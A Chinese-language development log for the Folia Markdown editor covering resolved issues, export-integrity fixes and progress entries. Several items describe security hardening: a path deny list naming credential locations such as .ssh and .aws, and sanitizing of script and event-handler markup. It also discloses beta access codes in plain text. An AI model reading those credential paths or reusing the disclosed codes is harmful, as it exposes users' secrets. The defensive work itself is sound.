- **问题摘要:** Rust `read_opened_document` 返回 `Vec<u8>` 被 Tauri 序列化成 JSON 数字数组（10MB→30-40MB）；TOC 全文正则每键提取。改为返回 `tauri::ipc::Response` 原始字节；TOC 改 150ms 防抖；>10MB Rust metadata 拦截。
- **验证:** 见 CHANGELOG [0.4.0] Performance / DEC-091。

#### ✅ ISS-160 本地相对路径资源解析路径遍历防护与扩展范围（v0.4.0 / DEC-098）

- **状态:** 已完成（已合并）。
- **问题摘要:** `resolveLocalResourcePath` 无敏感路径防护；`resolveLocalImages` 仅覆盖 `<img src>`。新增 `isSensitivePath` 黑名单（/etc /System .ssh .aws C:\Windows 等），保留合法 `../`；扩展到 source/video poster/srcset/CSS background-image。
- **验证:** 见 CHANGELOG [0.4.0] Changed / DEC-098。

#### ✅ ISS-161 桌面端真机 CDP 端到端验证脚本（v0.4.0）

- **状态:** 已完成（已合并）。
- **问题摘要:** 缺少覆盖 WKWebView 真实桌面行为的验证手段。新增 `scripts/etv-folia.mjs`，通过 Playwright `connectOverCDP` 直连 `tauri dev` WKWebView（127.0.0.1:9222），跑键盘快捷键回归、拖放 IPC 可达性、Tauri IPC round-trip 三场景。仅 macOS，不进 GitHub Actions。
- **验证:** 见 CHANGELOG [0.4.0] Added；新增 `npm run etv:dev` / `etv:run` / `etv`。

#### ✅ ISS-162 文件外部改动监听安全模式（v0.4.0）

- **状态:** 已完成（已合并）。
- **问题摘要:** 需监听文件外部改动并防敏感目录。Rust 基于 `notify = "6"` 实现 `watch_path`/`unwatch_path`；`validate_watch_path` 拒绝相对路径、系统根黑名单、不存在路径；macOS/Windows 大小写不敏感统一处理；`unwatch_path` 幂等。
- **验证:** 见 CHANGELOG [0.4.0] Added；新增 13 个 Rust 单测（黑名单/相对路径/大小写/100 次 watch 不泄漏/last_event 推进）。

#### ✅ ISS-163 切换标签时左侧大纲（TOC）不随激活标签更新（v0.3.22）

- **状态:** 已完成（已合并）。
- **问题摘要:** `AppLayout` 的 `setToc` 仅由 open/openPath/handleContentChange 触发，无 effect 监听 `activeTabId` 变化，switchTab 后 TOC 仍展示上一个 tab。改为 lazy initializer + render-time `lastTocTabId` 同步重置 + 仅依赖 activeTabId 的 useEffect 取消旧 tab 防抖刷新。
- **验证:** 见 CHANGELOG [0.3.22] Fixed；node + playwright 注入 2 tab session，13/13 断言通过（含 main 分支反向验证）。

#### ✅ ISS-164 多窗口 tear-off tab / merge-back tab（v0.4.0 / DEC-102）

- **状态:** 已完成（已合并）。
- **问题摘要:** 主窗口 tab 拖出成独立窗口，独立窗口 tab 拖回合并。Rust `create_tab_window`（WebviewWindowBuilder）+ 前端 session 方案 1（YAGNI，useReducer+localStorage，Tauri event bus 同步，last-write-wins）。
- **验证:** 见 CHANGELOG [0.4.0] Added / DEC-102；`tabWindowService.test.ts` 27 单测 + Rust 8 单测。

#### ✅ ISS-165 内测授权码改为 ywxlaw（v0.4.0 / PR #44）

- **状态:** 已完成（已合并）。
- **问题摘要:** 内测授权码由 `FOLIA-BETA-2026` 改为 `ywxlaw`（用户微信号，便于识别归属；大小写不敏感，输入经 `toUpperCase` 归一化）。
- **验证:** 见 CHANGELOG [0.4.0] Changed。

#### ✅ ISS-166 Word 预览面板纸张两侧明显留白、内容区被挤压（v0.3.22 / v0.4.0 / DEC-097）

- **状态:** 已完成（已合并）。
- **问题摘要:** `PREVIEW_HORIZONTAL_PADDING = 56` 预留过多 + scroll padding 偏大，纸张仅占面板约 88%。改为 56→16 + scroll padding 收紧 + pages gap 22→12。
- **验证:** 见 CHANGELOG [0.3.22] Fixed / DEC-097；node+playwright 截图实测纸张宽度 404px→444px。

#### ✅ ISS-167 最近文件首页支持删除单个记录与清空全部（v0.4.0）

- **状态:** 已完成（已合并）。
- **问题摘要:** 需删除/清空最近文件。每条右侧加「×」移除按钮（hover 变红），列表标题区加「清空最近」按钮（原生确认对话框防误操作）；`sessionReducer` 新增 `removeRecentFile`/`clearRecentFiles` action，随会话持久化。
- **验证:** 见 CHANGELOG [0.4.0] Added。

#### ✅ ISS-168 Markdown 阅读预览区内联 SVG 完全不显示（v0.3.22）

- **状态:** 已完成（已合并）。
- **问题摘要:** `PreviewPane` 用 Vditor/Lute 内置 sanitize（`markdown.sanitize: true`），白名单不含 svg 系列标签，整块 SVG 被过滤为空白。改为 `markdown.sanitize: false` 让 svg 透传，新增 `sanitizeForVditor()`（DOMPurify html/svg/svgFilters）在 `after()` 后处理——保留 svg 与子元素及滤镜，剥离 script/on*/javascript:。未采用预处理 md 源方案（DOMPurify 会把裸尖括号转义破坏代码块）。
- **验证:** 见 CHANGELOG [0.3.22] Fixed；编辑器面板（WysiwygEditorPane）后续由 ISS-170 完结。

#### ✅ ISS-169 预览 sanitize 加固，消除 onerror/onload 理论窗口（v0.4.0 / DEC-099）

- **状态:** 已完成（已合并）。
- **问题摘要:** ISS-168 的 `after()` 后处理依赖同步时序，理论非绝对安全。sanitize 改在 Vditor.preview `transform(html)` 钩子（innerHTML 前同步调），危险元素从未以危险态插入 DOM。
- **验证:** 见 CHANGELOG [0.4.0] Fixed / DEC-099；`PreviewPane.test.tsx` 4 测试 + ISS-168 的 6 测试继续覆盖。

#### ✅ ISS-170 IR sanitize 回归与 tear-off 窗口 tab 过滤（v0.4.0 / DEC-104）

- **状态:** 已完成（已合并）。
- **问题摘要:** IR sanitize 只清 preview DOM 不清隐藏 marker，保存时从 marker 还原 script/onerror；tear-off 窗口未过滤 tab。sanitize 同时清 marker 文本；input() 用 sanitize 后 getValue()；独立窗口 URL 加 tabIds 过滤。review follow-up 三点（bootstrap 空 tabIds 走占位 / sanitize 命中跳过 restore / try-finally + cancelled）。
- **验证:** 见 CHANGELOG [0.4.0] Fixed / DEC-104；新增 Lute round-trip / session bootstrap / tabIds URL 等单测 + Vite dev Playwright 实测。

#### ✅ ISS-171 恢复 vitest 测试套件（v0.4.2）

- **状态:** 已完成（已合并）。
- **问题摘要:** v0.3.19 起 React 19 production 不导出 `act`，11 文件 39 用例报 `act is not a function`；4 个用 node:fs/node:path 的测试在 jsdom 被 vite externalize。vitest worker 显式设 `env.NODE_ENV=development` 加载 react.development.js；4 个 node-only 测试加 `// @vitest-environment node`，docxXml 手动注入 jsdom 全局。
- **验证:** 见 CHANGELOG [0.4.2] Fixed；vitest 368/368 全绿（修复前 43 failed）。

#### ✅ ISS-172 read/write_opened_document 补敏感路径黑名单（v0.4.2）

- **状态:** 已完成（已合并）。
- **问题摘要:** 防止前端或被 XSS 注入的代码用合法后缀旁路读取敏感文件。与 ISS-162 `watch_path` 共享同一份 `DENY_PATH_PREFIXES`；`is_denied_root` 在扩展名校验后立即检查，命中即拒绝（不读 metadata 避免暴露存在性）。
- **验证:** 见 CHANGELOG [0.4.2] Fixed；新增 3 个 Rust 单测（读拒绝/写拒绝/普通路径不受影响）。

#### ✅ ISS-173 新增 CI workflow（v0.4.2）

- **状态:** 已完成（已合并）。
- **问题摘要:** 仓库无 CI 跑测试，回归一路畅通至 v0.4.1 release。`.github/workflows/ci.yml` 在 push/PR 触发，跑 `npm ci` → typecheck → lint → test → build（ubuntu-latest）；`CONTRIBUTING.md` §3.1 新增「CI 必须绿」硬性 gate。Tauri 编译与 Gitee 同步继续由 release.yml 负责。
- **验证:** 见 CHANGELOG [0.4.2] Changed。

#### ✅ ISS-174 tear-off 独立窗口顶部白线 + tear-off 改纯 drag（v0.4.2 / DEC-110）

- **状态:** 已完成（已合并）。
- **问题摘要:** 独立窗口缺与主窗口一致的装饰，NSWindow 标题栏分隔白线；tear-off 体验与浏览器不一致（tab ⤴ 按钮 + toolbar X 关闭按钮）。`create_tab_window` 补齐窗口装饰；tear-off 改纯 HTML5 drag，移除按钮，关闭走 OS 原生红绿灯/X；drag-out 仅源窗口≥2 tab 启用；清理 dead code。
- **验证:** 见 CHANGELOG [0.4.2] Fixed / DEC-110。

#### ✅ ISS-176 Markdown 内联 SVG 在主编辑器/HTML 预览/Word 预览被截断或变白（v0.4.4 / DEC-112）

- **状态:** 已完成（已合并）。
- **问题摘要:** Vditor IR/Lute 把多行 SVG 拆成多个 html-block，marker 截成只有背景 rect 片段；旧清洗补闭回写污染 session。按原始 Markdown SVG 块修复 IR 可见预览，安全跳过无害 marker，preview 前用占位符保护完整 SVG；HTML/Word 预览移除 preview chrome。
- **验证:** 见 CHANGELOG [0.4.4] Fixed / DEC-112；Playwright Chromium 注入 ch07.md，三 surface 均 7 张完整 SVG，session 干净。

#### ✅ ISS-178 HTTPS 图片（含 WebP）在主编辑器/预览窗不显示（v0.4.6 / PR #62 / DEC-116）

- **状态:** 已完成（已合并）。
- **问题摘要:** CSP `img-src`/`media-src` 只放行 self/asset/http/data/blob/file，无 `https:`，WebView 拒绝加载 https 图片。img-src/media-src 加 `https:`；connect/frame/font 维持原状；tauriCapabilities.test 加 https: 断言。
- **验证:** 见 CHANGELOG [0.4.6] Fixed / DEC-116；Vite dev + Playwright 探针修复前 naturalW=0 + CSP error，修复后 COS WebP 1280×720；Tauri dev 实测 4 种引用方式全正常；test 47/388 全绿。

#### ✅ ISS-179 富媒体统一渲染治理 Phase 0~4（v0.5.0 / v0.6.0 / DEC-119/120/121）

- **状态:** 已完成（已合并）。
- **问题摘要:** 富媒体跨 surface 渲染不一致（主 IR 含 SVG / HTML 复制无 SVG / Word 预览 svg=0）。Phase 0 fixture+红测试；Phase 1 RenderCoordinator（DEC-120）；Phase 2 input 回调 resolveLocalImages + e2e fixture 矩阵；Phase 3 imageAssetService（DEC-121）；Phase 4 CI playwright job；v0.6.0 完成粘贴/拖入图片落盘（保存前写 `文档名.assets/` 替换 blob:）。另补记 Mermaid foreignObject 被 DOMPurify 剥离修复（§9.2）。
- **验证:** 见 CHANGELOG [0.5.0] Added / [0.6.0] Fixed / DEC-119；Phase 0 红→绿，CI 矩阵 10/10，vitest 408/408。

#### ✅ ISS-180 设置页首次打开白屏/骨架闪烁（v0.6.0 / v0.6.1 / DEC-124）

- **状态:** 已完成（已合并）。
- **问题摘要:** 双层 Suspense（外层 SettingsPage lazy + 内层 GeneralSection lazy）+ preloadSettingsPage fire-and-forget 致首次打开约 300ms 低对比骨架。v0.6.0 默认 section 静态导入移出内层 Suspense + 骨架对比度提升；v0.6.1 外壳改静态导入剥外层 Suspense + Cmd+, 改 `preloadSettingsPage().then(setSettingsVisible(true))`。
- **验证:** 见 CHANGELOG [0.6.0] Fixed / [0.6.1] Fixed / DEC-124；E2E 首帧非 fallback 契约（MutationObserver 截首帧，skeleton 0 帧，真实内容同帧齐备）。

#### ✅ ISS-181 Word 导出预设 schema 治理基础 + H5/H6 标题（v0.6.0 第一/二期）

- **状态:** 已完成（已合并）。
- **问题摘要:** 导入器对未知字段完全静默放行；H5/H6 导出被当普通正文。第一期引入 `schemaVersion` + 未知字段诊断（warning 不阻断，字段被忽略）；新增 `docs/word-preset-capabilities.md` 能力矩阵。第二期 `PresetConfig.titles` 新增 level5/level6，parser 正则放宽到 `#{1,6}`，4 个内置预设提供默认值，预览侧补变量与样式。
- **验证:** 见 CHANGELOG [0.6.0] Added；新增真实 DOCX XML 回归验证 `<w:pStyle w:val="Heading5/6"/>` 与预设字号。

#### ✅ ISS-182 Word 纸张预览配置映射消除预览/导出差异（v0.6.0 / DEC-123）

- **状态:** 已完成（已合并）。
- **问题摘要:** 预览/导出在表格边框、标题粗体、表格布局、页码四处「可模拟但映射错误」差异误导用户。按「快速 HTML 模拟 + 权威 DOCX 导出」修 4 处；超高内容块 `content-overflow-truncated` 诊断告警。
- **验证:** 见 CHANGELOG [0.6.0] Fixed / DEC-123；新增单测覆盖表格边框/标题粗体/页码。

#### ✅ ISS-183 最近文件过多时首页欢迎区消失且无法滚回（v0.6.0）

- **状态:** 已完成（已合并）。
- **问题摘要:** `.recent-page` 同时 `overflow:auto` + `align-items:center`，内容高于视口时居中把容器顶部推到负坐标滚不到。溢出时改顶部对齐（少量记录仍视觉居中）、长路径单行省略（hover tooltip 保留完整路径）、默认只展示前 6 条 + 「显示全部 N 条」按钮。
- **验证:** 见 CHANGELOG [0.6.0] Fixed；新增响应式 E2E 覆盖 20 条长路径在 800×600 / 默认视口下标题与主操作始终可见。

#### ✅ ISS-185 设置页栏目切换时内容区闪一下（v0.6.2 / DEC-127）

- **状态:** 已完成（已合并）。
- **问题摘要:** 非默认栏目点击后立即卸载当前内容显示 SectionFallback。左侧选中态立即响应，右侧 deferred section 保留上一栏目，目标 chunk 就绪后一次性提交；鼠标/键盘/点击预热 chunk。
- **验证:** 见 CHANGELOG [0.6.2] Fixed / DEC-127；延迟 EditorSection chunk 逐帧 E2E，加载期间旧内容可见、`.settings-section-loading` 全程 0 帧。

#### ✅ ISS-186 长文章点击侧边 TOC 跳到错误标题或停在中间（v0.6.2 / DEC-128）

- **状态:** 已完成（已合并）。
- **问题摘要:** TOC/源码/WYSIWYG 跳转各自维护定位逻辑。共用 `tocService` 标题模型；解析器按行识别 ATX 标题排除 fenced code；DOM 绑定只选 Vditor 真实标题；重复标题按顺序绑 toc-N；>1.5 视口即时定位近距离保留平滑。
- **验证:** 见 CHANGELOG [0.6.2] Fixed / DEC-128；新增单测 + 30 节长文逐像素 E2E。

#### ✅ ISS-187 跨父目录的本地相对路径图片在 WYSIWYG 中只显示替代文字（v0.6.3 / DEC-129）

- **状态:** 已完成（已合并）。
- **问题摘要:** Vditor 后处理清洗移除已转换好的 `asset:` 地址但保留原始 Markdown 链接标记，`../../figures/...` 合法路径丢失。从 IR 标记恢复原始相对地址，重走本地资源解析与敏感路径检查后生成可加载 URL；监听 Vditor 初始化/setValue/清洗引起的媒体节点替换。未放行 `asset:` 或扩大 scope。
- **验证:** 见 CHANGELOG [0.6.3] Fixed / DEC-129。

#### ✅ ISS-190 代码块复制按钮（Unreleased）

- **状态:** 已完成（已合并）。
- **问题摘要:** 主编辑器（即时渲染 IR）与 HTML 预览面板的代码块需悬停复制按钮。新增 `codeBlockCopyService`，用 mouseover/mouseout 事件委托 + scroll(capture) + ResizeObserver 几何跟随定位，按钮挂独立 overlay 层绝不进入 Vditor IR DOM（避免被 getValue 写回污染），绝不使用 MutationObserver；富媒体重渲染时 `pre.isConnected === false` 自动隐藏；mermaid 等图表块不出按钮。复制走 `clipboardService.writeText`（navigator.clipboard 优先，失败降级 execCommand）。
- **验证:** 见 CHANGELOG [Unreleased]；`codeBlockCopyService` 14 项单测 + `WysiwygEditorPane` 2 项集成测试；typecheck/lint/613 单测/build 全绿；静态断言无 `new MutationObserver`。**真机 NOT_VERIFIED**：WKWebView 内 hover 淡入与真实剪贴板写入须 tauri dev 真机确认。

#### ✅ ISS-191 主题系统（Unreleased / #123 / DEC-137）

- **状态:** 已完成（已合并）。
- **问题摘要:** 内置只有浅色/深色，缺多元护眼主题与自定义。内置 6 套主题（浅色/羊皮纸/青纸/深色/夜墨/古典）+ 自定义 CSS 导入（槽位+license，标准 2/内测 8）；CSS sanitize；作用范围严格限定阅读写作环境，导出面不消费主题变量加 e2e 守卫；`theme` 升级为 `themeId: string` 旧值迁移。
- **验证:** 见 CHANGELOG [Unreleased] / DEC-137；typecheck 0 / lint 0 / npm test 709/709 / build / e2e theme-system-guards 2/2。**真机 NOT_VERIFIED（移交用户）**。

#### ✅ ISS-192 设置「设为默认 Markdown 应用」按钮（Unreleased / #118）

- **状态:** 已完成（已合并）。
- **问题摘要:** 系统已知 Folia 能打开 .md 但不会自动设为默认。设置页新增按钮一键注册为系统 .md/.markdown 默认打开程序：macOS 新增 Rust 命令 `set_as_default_markdown_app` 调 `LSSetDefaultRoleHandlerForContentType`（UTI `net.daringfireball.markdown`，bundle id 取自 tauri.conf.json identifier）；非 macOS 返回 `unsupported` 哨兵串，前端展示引导文案。用 `std::process::Command` 而非 Tauri shell plugin 避免引入 shell 执行权限。
- **验证:** 见 CHANGELOG [Unreleased]；Rust `build_set_default_markdown_jxa` 纯函数断言 + 前端 `defaultAppService.test`（6 case）+ `GeneralSection.test`（5 case）。**NOT_VERIFIED**：osascript 经 `LSSetDefaultRoleHandlerForContentType` 真正改变系统默认应用须真机验证。详见 DEC-137。

### Word 并行导出隔离（数据完整性审计候选，2026-12-30）

- [x] **复现：** 主线 Chromium 应用中从合成文档 a 发起 Word 导出，在首张相对图片读取期间切换到 b 发起第二份导出。四张不同色 1px PNG 分属两个合成目录。按顺序释放读取后，旧实现 a 的实际 DOCX 嵌入 b 的第二张图，b 的实际 DOCX 缺失第二张图；正文保持各自正确。仅 native IPC 被模拟，实际转换、保存入口和 ZIP 内容均验证。
- [x] **修复：** 各次 `markdownToDocx` 独立携带 `docPath`，经解析分块、图片读取传递，无共享模块可变状态。保留现有绝对/相对路径、读图命令、失败文本占位与单文档导出；不改权限、文档保存、编码或另存语义。
- [x] **验证：** 红绿浏览器回归检查两份文件的相对路径与精确 PNG 字节、正文、普通缺图占位；生产构建入口同时通过恢复副本异目录另存后 Word 出件的既有单次导出测试。Vitest 1113/1113、typecheck、lint、build、离线 Cargo check 通过；布局和文档完整性 E2E 125/125，最终增强用例与既有单文档导出的生产构建 E2E 2/2。
- [ ] **待验：** 原生 macOS WKWebView 和 Windows WebView2 的真实保存对话框与并行导出落盘尚未覆盖，保持 draft，待复核。

### Word 导出未落盘图片（云端数据完整性候选，2026-12-30）

- [x] **复现：** 精确 main `02da041` 的实际资源注册、Word parser、DOCX 构建和保存服务合成测试，保存前 Word 出件零图且含临时图占位，保存后嵌入精确 PNG。仅模拟文件选择和原生 IPC。
- [x] **候选：** 基于 #246 `0f68290` 的调用级资源路径上下文，另传本次正文引用的已注册内存图片；不保存或改写原稿，也不扩大读取权限、绕过 20 MiB 单图限制。失效、格式/大小或 Word 不支持位置的临时图拒绝出件并明确提示。已有已落盘图和失败占位保持原合同。
- [x] **#247 接续核验：** 既有 `probe-247.log` 中尖括号临时图丢失、波浪线围栏误出图两项失败；共享图片识别及围栏闭合规则，按临时地址和出现次数核对，无法处理的位置在保存前报错。另复现围栏内带尾随文字的伪闭合导致 HTML 示例被转为表格，统一表格扫描的闭合判定后通过。合成 IPC 测试检查 DOCX 图片精确字节、缺图提示、代码文本及不写原件；覆盖重复和不同临时地址、尖括号标题及本地图路径。
- [x] **#247 独立预审修复：** 使用 CommonMark 语法树核对图片、引用定义及 HTML 图片，区分代码和普通链接；地址按转义与实体语义处理，未支持位置在保存前报错。合成回归初次 7 项失败；修复后 6 个相关测试文件 107 项通过，检查 DOCX 图片字节和不弹保存框，未支持位置提供候选行号（HTML 块按起始行）；最终专项复测 25 项、typecheck、lint 和 diff 检查通过。
- [x] **#247 最终复审修复：** 注释按 CommonMark 语法树识别并等长遮盖，以原文位置逐个核对临时图片；缩进代码不触发图片读取，表格扫描跳过缩进代码。两项复现先红后绿，DOCX 检查围栏字面文本、CRLF 行号、真实表格、重复图片及原始 PNG；同址行内遗漏在保存前拒绝。专项 4 文件 77 项通过；最终全量 Vitest 88 文件 1165 项通过；typecheck、lint、diff check 通过。普通非临时图片沿用原有占位与兼容合同。
- [x] **#247 再次复审修复：** HTMLBlock 中的实际注释等长遮盖，跨空行的注释继续保护，属性、原始文本元素及代码中的字面标记保留；CRLF 解析视图保持原文偏移。引用标签采用 Unicode 16.0.0 完整默认大小写折叠，压缩表可由本机 Python 生成并核验；正常中文引用与无关临时定义不误报。原始隐藏备注泄露、STRASSE/straße 漏检、中文误报及跨块泄露均先红后绿；Python 全码点对照 0 差异；专项 4 文件 85 项、全量 Vitest 88 文件 1189 项、typecheck、lint 及 diff check 通过。
- [x] **#247 最后边界回归：** 引用标签保留实体和反斜杠的原始标签拼写，资源目的地址独立解码；仅归一化 ASCII 空白，保留不换行空格和全角空格的标签区别，避免不同标签被错误合并。跨 HTMLBlock 注释没有可确定闭合位置时在保存前明确停止导出，避免删除后续正文。覆盖定义正反顺序、普通引用对照和未闭合备注；最后两轮分别全量 1192 项及专项 52 项通过，typecheck、lint 通过。
- [ ] **待验：** Linux 云端 Chromium 启动器缺实际二进制，WYSIWYG 真实交互及 macOS WKWebView/Windows WebView2 原生保存对话框和落盘未覆盖。当前为隔离本地候选，不直接合并或发布；需在 #246 采用后复核。

## 进度日志

### 面板异常隔离、快捷新建和草稿返回（2026-12-29）

- **来源与范围** 基于主干 `02da041`，按用户要求采用 [#24](https://github.com/cat-xierluo/Folia/pull/24) 的局部错误边界思路和 [#22](https://github.com/cat-xierluo/Folia/pull/22) 的快捷新建与返回操作，沿用当前多标签会话。Codex 在 `fix/repo/pane-recovery-and-drafts` 集成，独立工作树 `folia-draft-origin` 提供来源标签逻辑和回归初稿。独立复审、CI 和合并结果见本分支对应的 PR。
- [x] **面板恢复** 首先在主干生产构建阻断源码和 Word 预览分包，均复现整窗空白。修复后验证持续失败时切模式、关预览和切标签，恢复后在原页重试。同一正文节点保持挂载，期间可继续输入。表格弹窗加载失败时可按 Esc 退出。另测运行时渲染异常、异常提示不包含原始错误和加载中切换文档。
- [x] **草稿返回** 主干上快捷键未建稿，欢迎页新建后放弃会选中末尾的其他文档。验证两种修饰键、欢迎页、最后输入、取消与保存、后台关闭、来源已关闭、嵌套草稿、会话恢复与标签上限。原「+」保留欢迎页。
- **回归检查** 旧 #179 用例等待开发环境的源模块，在主干和候选的生产包中均超时。改为检查快速切换后的实际编辑、未保存标记、持久化正文和诊断日志，在主干生产包和候选开发入口均通过，开发入口连续通过 3 次。
- **本地验收** 首轮生产构建、类型检查、严格 lint 及 87 个文件的 1,126 项单测通过，8 组浏览器回归 96/96；复审修正后为 1,127 项和 100/100，新增 10 项在开发入口和生产构建均通过。另测 DOCX、英日文窄屏公众号预览、渲染异常、取消保存及异常清单，6/6 通过。
- **覆盖边界** 离屏 WKWebView 按本地 `tauri://` 地址重试源码和 Word 分包。隐藏视图未自然触发分页及编辑器的帧回调，仅在测试页驱动帧回调后，分页、新建、输入、确认放弃和返回原标签通过。使用合成按键、文档与桌面事件，未操作系统键盘、剪贴板或前台窗口，未验证打包应用的原生快捷键分发。

### 云端整体验收的三项缺陷（2026-12-29）

- **来源与范围** 用户要求修复主干 `997a32f` 上复现的三项问题，补回归后提交一个 PR。Codex 在短期工作树 `folia-conflict-svg`（`fix/repo/external-conflicts-and-svg`）集成，SVG 修复来自独立工作树 `folia-focus-svg`。复核结论、最终 CI 和合并状态见 [PR #234](https://github.com/cat-xierluo/Folia/pull/234)。
- [x] **同一路径多标签** 外部修改后分别保护所有未保存标签，其余标签共用一次读盘。覆盖新输入、慢读与排队的自动保存，确认不会把旧内容写回。
- [x] **跨窗口和会话恢复** 移交、回收或恢复后继续保护冲突。旧草稿先比对磁盘和基线，读盘失败或版本不符时要求用户处理。验证了忽略提示、明确保存或重载，以及基线相同时的正常自动保存。
- [x] **公众号动画** 保留已校验的文档内动画目标。验证 `href`、`xlink:href` 及二者并存时，预览、复制和下载 HTML 的实际动画对象，保留对外部引用的拒绝测试。
- **首版证据** 构建与严格 lint 通过，单测 1,099/1,099，生产构建的文档完整性、会话恢复和 SVG 浏览器测试 52/52。重放原验收用例，四份临时文档均未被写入，读回仍为外部版本。两个离屏 WKWebView 在模拟桌面事件下通过正常移交及通知丢失、读取和清理故障测试。浏览器本地测试用内存剪贴板，未实测原生拖窗、系统文件监听或微信客户端。
- **首轮复核与修订** 独立审查发现手动裁决与新通知交错、撤销至干净、同 ID 回收及干净标签交接期间的遗漏。首版在新增的 7 项单测上失败。补入按路径核对通知版本、回执有疑问时比对实际磁盘、接管干净快照后首次自动保存前验证，并保留未裁决的干净冲突。复核单测 196/196。标签超限与批量关闭也补入两项先失败的回归，修订后会话与持久化测试 92/92。
- **浏览器验收** [首轮 CI](https://github.com/cat-xierluo/Folia/actions/runs/52519277344) 的两个窗口用例在建窗命令前就读取了窗口编号。改为等待实际建窗回执。生产入口 58/58 通过，覆盖手动重载期间再次修改、写入后回执延迟、撤销后再次通知、窗口异常退出和交接间隙。追加测试复现自动保存将自身通知当作冲突，手动与自动保存现共用回读核对。[第二版 CI](https://github.com/cat-xierluo/Folia/actions/runs/52521946568) 三项通过，本地单测 1,109/1,109，生产浏览器 60/60。
- **第二轮复核与修订** 另存目标在准备期间改变、窗口收回冲突与旧回执交错，以及转码和 Markdown 归一化影响回执核对。针对这三种情况新增 7 项浏览器回归，在第二版生产构建全部失败。修订后 7/7 通过，覆盖 UTF-8、GBK、GB18030 偏好下的原始字节校验、重开和再次编辑。测试窗口按路径共用模拟文件，并核对最终内容。接管窗口中不同 ID 的同路径标签也须先核对基线。[第三版 CI](https://github.com/cat-xierluo/Folia/actions/runs/52524125276) 三项通过，本地单测 1,111/1,111，生产浏览器 67/67。
- **第三轮复核与修订** 打开文件时保留能核对原始字节的基线，避免 BOM、外部转码和图片地址空格变化被装载处理掩盖。旧会话没有基线时保留草稿并提示用户，手动保存可恢复自动写入。同路径回收通知打断首次核对时重新调度，分别验证版本一致和已变化。新增的 8 个浏览器用例在第三版上 7 项失败、原件未变的对照通过。修订后 8/8 通过，生产浏览器三组回归共 75/75。原验收的 4 份临时文档均保留外部内容，离屏双窗口的正常和故障移交均通过。

### 文档完整性审计的 PR 与复核（2026-12-29）

- **来源与范围** 用户要求推送并创建一个 PR，经独立审查且 CI 通过后合入 main。沿用下方项目审计成果，发布候选见 [PR #233](https://github.com/cat-xierluo/Folia/pull/233)，最终提交、检查、审查及主干采用以该 PR 的记录为准。未包含应用发版、其他 Issue 关闭或本机主目录同步。
- **工作树** Codex 在同一基线的短期树 `folia-pr`（`fix/repo/document-integrity-pr`）整合，替换旧状态栏示例中的个人目录，原审计分支保留在本地。Hume 在 `folia-history`（`fix/repo/source-tab-history`）修复源码历史，基于原候选。工作树采用后按授权回收。
- [x] **独立审查与复现** 初审由未参与实现的三个审查角色分别检查保存与窗口、图片与导出、界面与测试。原 Rust 实现未通过新增的卷大小写、目录内链接两项测试。修复后 Rust 95/95，`cargo check` 和 Clippy 通过。空标题测试分别检查首次和后续组合更新，专项 3/3，布局 58/58。
- [x] **跨窗口与撤销** 首次提交的 CI 三项通过，但另外补充的三项回归在其生产构建均失败，覆盖提前关窗、目标窗口失联和保存期间撤销后错误的已保存标记。修订后，源窗口等待带本次编号的完整接收快照，未确认则恢复原稿。写入原路径后按实际落盘的正文重新判断后续编辑。源码标签分别保留撤销、重做和滚动位置。开发入口专项 10/10 通过。新增接收方配额失败与错误回执回归，完整验证记录随 PR 更新。
- [x] **第二轮返修** 扩展回归 175/177。连续两次保存时，首次写入更新保存基准会让第二次保存误判为正文已换。生产入口控制编辑器加载时序后复现右键菜单焦点丢失。复审还指出目标窗口提交与源窗口超时可能同时恢复同一标签。新增两次写盘中撤销与重做、窗口争用同一把锁以及延迟初始化菜单测试。保存基准的单独更新不再使排队的写入失效，交接双方用 Web Locks 串行确认，编辑器延迟就绪时保留菜单焦点。相关单测 115/115，无窗口 WKWebView 在应用来源下实测取得 Web Lock。最终页面与 CI 验收以同一 PR 记录为准。
- [x] **交接回执故障** 复审发现目标窗口接收后若单独回信失败，普通备份会覆盖回执，源窗口超时后又恢复同一标签。原生产构建新增的双窗口故障用例失败。修订为回执和正文一次写入，普通备份和重载持续保留各笔未确认回执。验证了两笔交接分别确认、超限时保留原备份及清理标记失败。会话与订阅单测 32/32，生产构建窗口交接 5/5，包括原失败用例。
- [x] **移交结果未知** 复审复现读取异常被当成拒收。生产构建新增的读取异常、取锁失败两项测试在修订前均失败。修订后自动重试，仍无法核实时保留独立备份。手动恢复可编辑文档使用新编号和空路径。会话、订阅、状态栏与标签单测 115/115，生产入口移交 7/7，含前述故障的扩展场景 64/64。两个离屏 WKWebView 使用同一非持久化存储和模拟桌面事件，通过正常移交及通知丢失、首次读取失败和清理失败叠加的场景。
- [x] **源码编辑测试时限** 两个应用测试在本机负载较高时超过 5 秒。临时延长时限后内容断言通过，关闭监听的测试替身仍未被调用。应用直接复用窗口模块已依赖的桌面事件接口，测试初始化加载真实编辑器，增加关闭监听绑定断言。用例在默认时限下复测 2/2。最终提交的完整回归与独立复核以本 PR 的记录为准。
- [x] **交接、回收与资源的复核** 复审提出的三项回归在原生产构建均失败。接收方先关闭时主窗口在清理快照前转存回执，源窗口保留当时的完整文本。手动恢复的副本用原目录解析图片，首次另存到其他目录先换算相对路径再处理新图。Codex 在 `folia-pr` 集成，Hume 在 `folia-history` 提供路径转换与测试。三窗口回收逐个核对三份正文，大文件重载核对原版本，异目录保存检查图片预览与 Word 包中的图片字节，生产入口专项 3/3。路径、保存、会话存储及标签归并单测 115/115。覆盖同盘与共享目录、跨盘相对链接拒绝、代码区和批量图片。完整构建及复核证据见本 PR。
- [x] **列表与样式资源** 独立复审发现列表续行、样式属性和样式块中的相对地址未随副本换算。Lute 实测段落续行仍显示图片。旧版新增的 4 项单测和 1 项生产入口回归均失败。改用项目已有的 Markdown 解析器识别代码范围，换算静态 CSS 地址，歧义时保留草稿并停止写入。路径、图片重读、保存、会话监听 66/66，生产入口从另存正文重新读盘，列表图片解码成功。两个离屏 WKWebView 正常交接和通知丢失叠加读取、清理故障均通过，桌面事件使用模拟输入。
- [x] **恢复副本中的公式与字面内容** 旧版单测和生产入口都复现公式中链接形文本被改写。含公式标记或 YAML 文档头时用内置 Lute 核对真实地址，同名公式正文、元数据逐字保留。修订后路径与重读单测 63/63，开发入口同时核对公式原文、列表图片、样式和重开后解码。全套回归按最终提交另核。
- [x] **恢复任务取消时避免重复读盘** [CI 运行 52485436762](https://github.com/cat-xierluo/Folia/actions/runs/52485436762) 的开发入口在重新挂载后收到两次读取，生产入口一次。模块加载后先检查任务是否已经取消，读盘后再核对当前快照。保留原有精确次数断言，并在图片解码后再次确认只读一次。开发入口复测 4/4，含 DOCX、读取失败和两项图片恢复。

### npm 生产依赖安全补丁（2026-12-29 安全专项）

